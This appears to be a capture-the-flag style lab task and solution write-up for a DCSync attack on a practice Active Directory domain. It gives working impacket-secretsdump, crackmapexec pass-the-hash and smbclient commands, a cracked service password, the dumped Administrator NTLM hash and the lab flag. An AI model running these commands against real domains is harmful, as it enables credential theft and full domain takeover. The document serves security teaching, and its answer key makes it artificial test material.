# Task 4. DCSync Attack

**Description**:

DCSync is a technique that abuses Active Directory replication rights. Instead of running code on the Domain Controller, an attacker impersonates a Domain Controller and requests password hashes directly from the real DC using the legitimate replication protocol.

    During your user enumeration, you noticed something interesting in one of the service account descriptions.
    A backup service account appears to have unusual privileges on the domain.
    These privileges, if abused, allow an attacker to extract every password hash in the domain  including the Administrator and krbtgt accounts.

This tells you svc_backup has special replication privileges on the domain

**Objective**:

Obtain the NTLM hash of the domain Administrator account and use it to authenticate to the Domain Controller without knowing the plaintext password.

**Hints**:

**Hint 1** : Where to start:

Look back at your enumeration output. One service account description tells you exactly what rights it has. That account is your entry point.

**Hint 2** : Getting credentials:

You already know how to extract credentials from accounts that have SPNs configured. That technique applies here too.

**Hint 3 **: Abusing the rights:

Once you have valid credentials for the privileged account, research what tool allows you to replicate domain secrets remotely. Think about what a Domain Controller does when it syncs with another DC.

**Hint 4** : Using the hash:

After running the replication attack, you will obtain the Administrator NTLM hash from the output. NTLM authentication accepts this hash directly to authenticate without needing the Administrator plaintext password.

This is called Pass-the-Hash.

The flag is stored in a location that only the domain Administrator can access. Once you authenticate as Administrator, you will know where to look.

**Tools**: impacket-secretsdump, smbclient --pw-nt-hash, crackmapexec

**Repo**:

- GitHub repository: `dlh-cyber_security`
- Directory: `Active_directory/0x02-AD_Enumeration_attack`
- File: `4-flag.txt`

## **Solution**:

**Goal:** abuse AD replication rights to pull every password hash in the
domain — including Administrator — without running code on the DC, then
use the Administrator NTLM hash to authenticate via Pass-the-Hash.

The entry point was already known from Task 2's discoveries:
`svc_backup`'s description read *"Backup Service Account - Has DCSync
rights"*, and its password (`Password1`) was already cracked via
Kerberoasting in the earlier project.

**1. Run the DCSync attack:**

```bash
impacket-secretsdump 'pentestlab.local/svc_backup:Password1@192.168.56.20' -just-dc
```

- `-just-dc` — performs the DRSUAPI-based replication attack only
  (skips local SAM/LSA dumping, which requires local file/registry
  access this account doesn't have). Impacket impersonates a domain
  controller and asks the real DC to "replicate" account secrets to it
  — the exact same legitimate protocol real DCs use to sync with each
  other (MS-DRSR), which is why this generates no obviously malicious
  event like code execution would.

**Result:** every domain account's NTLM hash, including:

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:b817733bdc947930b700cc2e567fb3ad:::
```

The last hex string before the triple-colon is the Administrator's NTLM
hash.

**2. Verify Pass-the-Hash authentication works — no plaintext password
needed, since NTLM accepts the hash itself as proof of knowledge:**

```bash
crackmapexec smb 192.168.56.20 -u Administrator -H 'b817733bdc947930b700cc2e567fb3ad'
```

- `-H` — supplies an NTLM hash in place of `-p` (password); `crackmapexec`
  performs NTLM authentication directly with the hash

Output included `(Pwn3d!)`, confirming full Administrator access.

**3. Access the Administrator-only share:**

```bash
smbclient //192.168.56.20/AdminProof -U 'Administrator' --pw-nt-hash -c 'get flag.txt'
```

- `--pw-nt-hash` — tells `smbclient` that the value entered at the
  password prompt is an NTLM hash, not a plaintext password, and to
  authenticate accordingly (the hash was entered interactively at the
  `Password for [WORKGROUP\Administrator]:` prompt)

`AdminProof` had been access-denied to every other account tried
throughout this whole engagement (including local admin `svc_backup` and
authenticated `svc_app`) — confirming it is genuinely restricted to the
Administrator account itself.

**Flag:** `FLAG_M2_T4{720d1ee8dff44fb50405480f1599512bdde8c20e956c98e14c4985bc653a}`
